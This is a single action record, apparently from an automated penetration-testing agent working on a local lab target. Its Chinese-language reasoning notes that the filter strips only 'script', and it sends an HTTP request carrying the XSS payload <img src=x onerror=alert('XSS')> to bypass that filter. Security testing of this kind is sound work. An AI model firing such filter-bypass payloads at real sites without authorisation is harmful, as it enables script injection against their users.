# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 基线发现过滤仅移除script关键字，alert和括号未被过滤，尝试img+onerror向量

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察img标签+onerror事件处理器是否被过滤","directly_call_identifier":"test_img_onerror_xss","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"name=\u003cimg src=x onerror=alert('XSS')\u003e","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32847/page"},"human_readable_thought":"基线发现过滤仅移除script关键字，alert和括号未被过滤，尝试img+onerror向量"}
```

